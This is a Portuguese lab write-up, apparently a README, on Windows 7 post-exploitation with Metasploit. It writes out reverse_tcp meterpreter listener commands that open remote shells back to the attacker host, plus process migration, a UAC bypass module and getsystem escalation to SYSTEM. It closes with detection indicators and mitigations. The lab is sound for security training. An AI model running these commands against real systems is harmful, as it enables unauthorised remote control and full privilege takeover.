# 🛡️ Lab 09: Pós-Exploração, Migração de Processos e Bypass UAC (Red & Blue Team)

Este laboratório demonstra o ciclo completo de pós-exploração em ambiente Windows utilizando o **Metasploit Framework**. O cenário abrange a obtenção de acesso inicial via *Reverse TCP*, o impacto da migração de processos no contexto de tokens de segurança, a execução de **Bypass UAC** para recuperação de integridade alta, o escalonamento para `NT AUTHORITY\SYSTEM` e a análise de indicadores de comprometimento (IoCs) sob a ótica de **Blue Team / SOC**.

---

## 🎯 Objetivos do Laboratório
* Estabelecer acesso remoto controlado via payload `windows/meterpreter/reverse_tcp`.
* Analisar a perda de contexto elevado ao migrar uma sessão para um processo gráfico de usuário (`explorer.exe`).
* Contornar o Controle de Conta de Usuário (**UAC**) configurado no nível padrão utilizando o módulo `exploit/windows/local/bypassuac`.
* Escalar privilégios para `NT AUTHORITY\SYSTEM` e validar os privilégios do token (`whoami /priv`).
* Documentar indicadores de detecção em rede/endpoint e medidas de mitigação.

---

## 🖥️ Arquitetura do Ambiente

| Função | Sistema Operacional | Endereço IP | Papel no Cenário |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | `192.168.56.102` | Servidor Web (Apache) e Listener C2 (`multi/handler`) |
| **Alvo** | Windows 7 (Build 7600 x64) | `192.168.56.104` | Estação de trabalho vulnerável (`Anderson-PC`) |

---

## 🚀 Passo a Passo da Execução (Red Team)

### 1. Acesso Inicial e Escalonamento Inicial (`Session 1`)
Após a execução do payload `Update.exe` na máquina alvo, a `Session 1` foi estabelecida na porta `4444` e elevada inicialmente via *Named Pipe Impersonation*:

```bash
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 4444
run

meterpreter > sysinfo
# Computer: Anderson-PC | OS: Windows 7 (6.1 Build 7600) | Arch: x64

meterpreter > getsystem
# ...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).
```

### 2. Migração de Processo e Impacto no Token de Segurança
Para evitar a queda da conexão caso o executável `Update.exe` (PID `2596`) fosse encerrado e realizar a transição para a arquitetura `x64`, a sessão foi migrada para o `explorer.exe` (PID `1736`):

```bash
meterpreter > migrate 1736
# [*] Migrating from 2596 to 1736 ...
# [*] Migration completed successfully.

meterpreter > shell
C:\Windows\system32> whoami
# anderson-pc\anderson
```

**Análise Técnica:** Ao migrar para um processo da sessão gráfica do usuário (`explorer.exe`), o Meterpreter herdou o token padrão (`Medium Integrity`), perdendo o contexto `SYSTEM` obtido anteriormente.

### 3. Contorno de UAC (`Bypass UAC`) e Nova Sessão (`Session 2`)
Com a `Session 1` em segundo plano (`background`), foi utilizado o módulo `exploit/windows/local/bypassuac` em uma nova porta (`2022`) para contornar a restrição padrão do UAC e abrir uma segunda sessão com integridade elevada:

```bash
use exploit/windows/local/bypassuac
set TARGET 0
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 2022
set SESSION 1
exploit
# [+] UAC is set to Default -> BypassUAC can bypass this setting, continuing...
# [*] Meterpreter session 2 opened (192.168.56.102:2022 -> 192.168.56.104:49165)
```

### 4. Escalonamento Final e Validação de Privilégios (`SYSTEM`)
Na `Session 2`, o comando `getsystem` elevou definitivamente o contexto para `NT AUTHORITY\SYSTEM`, habilitando privilégios críticos do sistema operacional (como `SeTcbPrivilege` e `SeLockMemoryPrivilege`):

```bash
msf exploit(windows/local/bypassuac) > sessions 2
meterpreter > getsystem
meterpreter > getuid
# Server username: NT AUTHORITY\SYSTEM

meterpreter > shell
C:\Windows\system32> whoami
# nt authority\system
C:\Windows\system32> whoami /priv
```

---

## 🔍 Análise de Detecção (Visão Blue Team / SOC)

Durante a execução desse fluxo, um analista de SOC pode identificar a intrusão através dos seguintes indicadores (IoCs):

1. **Conexões de Rede Anômalas:** Processos nativos que normalmente não mantêm túneis TCP persistentes com IPs internos não administrativos (como `explorer.exe` comunicando-se na porta `4444` ou processos temporários na porta `2022`), visíveis via `netstat -ano`.
2. **Criação de Arquivos Temporários e DLL Hijacking:** O módulo `bypassuac` grava artefatos executáveis/DLLs em diretórios temporários (`%TEMP%`) para forçar o carregamento privilegiado por binários confiáveis do Windows.
3. **Eventos de Criação de Processos (Event ID 4688 / Sysmon ID 1):** Execução de processos filhos inesperados (`cmd.exe`) spawned diretamente por `explorer.exe` ou processos elevados sem interação direta do usuário.

---

## 🛡️ Medidas de Mitigação e Hardening
* **Configuração Rigorosa do UAC:** Elevar o nível do UAC para **"Sempre notificar" (Always Notify)** via GPO, impedindo que processos silenciosos elevem privilégios sem consentimento explícito na área de trabalho segura (*Secure Desktop*).
* **Princípio do Menor Privilégio (PoLP):** Remover contas de usuários cotidianos do grupo local `Administrators` — o Bypass UAC só funciona quando a conta comprometida já possui privilégio administrativo em modo filtrado.
* **Monitoramento EDR / Sysmon:** Implementar regras de detecção para criação de arquivos executáveis/DLLs em `%TEMP%` e monitoramento de criação de *Named Pipes* suspeitos.
* **Ciclo de Vida de Sistemas:** Migrar estações legadas (Windows 7) para versões suportadas com proteções modernas de memória e *Credential Guard*.

---

## ⚠️ Disclaimer
*Este laboratório foi desenvolvido estritamente para fins educacionais em ambiente virtualizado isolado e controlado.*
